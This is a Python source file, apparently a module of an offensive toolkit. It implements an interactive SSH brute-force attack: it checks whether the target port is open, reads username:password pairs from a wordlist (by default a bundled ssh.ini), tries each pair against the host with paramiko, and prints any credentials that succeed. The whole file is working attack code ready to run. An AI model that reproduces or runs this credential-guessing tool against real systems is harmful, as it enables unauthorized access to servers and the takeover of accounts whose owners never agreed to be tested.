import os
import socket
import paramiko

BASE_DIR = os.path.dirname(os.path.abspath(__file__))


def _run_ssh_bruteforce(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(10)
    try:
        connect = s.connect_ex((host, port))
    except socket.error as e:
        print("Error : %s" % e)
        return
    finally:
        s.close()

    if connect != 0:
        print("[+] Port %s: Closed" % port)
        return

    print("[+] Port %s: Open" % port)
    wordlist = input("Enter Wordlist location (Press Enter for Default Wordlist) : ").strip().strip('"')
    if wordlist == '':
        wordlist = os.path.join(BASE_DIR, "src", "ssh.ini")

    try:
        with open(wordlist, "r", encoding="utf-8") as f:
            lines = f.readlines()
    except OSError as e:
        print("Error reading wordlist: %s" % e)
        return

    for line in lines:
        if ':' not in line:
            continue
        username, password = line.split(':', 1)
        username = username.strip(":")
        password = password.rstrip("\r\n")
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        print("Checking with Username : %s , Password : %s" % (username, password))
        flag = 2
        try:
            client.connect(host, port=port, username=username, password=password, timeout=10)
            flag = 0
        except paramiko.AuthenticationException:
            flag = 1
        except socket.error as e:
            print(e)
        except KeyboardInterrupt:
            print("\n User Interrupt! Returning...")
            return
        finally:
            client.close()

        if flag == 0:
            print('')
            print("Credentials Found")
            print("Username : %s" % username)
            print("Password : %s" % password)
            print('')
            return
        elif flag == 1:
            print("Invalid Credentials")


def ssh(host, port):
    print("1. Default Port (22)")
    print("2. Custom Port")
    try:
        choice = int(input("BruteForce >> ").strip())
    except ValueError:
        choice = 1

    if choice == 2:
        try:
            custom_port = int(input("Enter the Custom SSH Port : ").strip())
        except ValueError:
            print("Invalid port")
            return
        _run_ssh_bruteforce(host, custom_port)
    else:
        _run_ssh_bruteforce(host, 22)
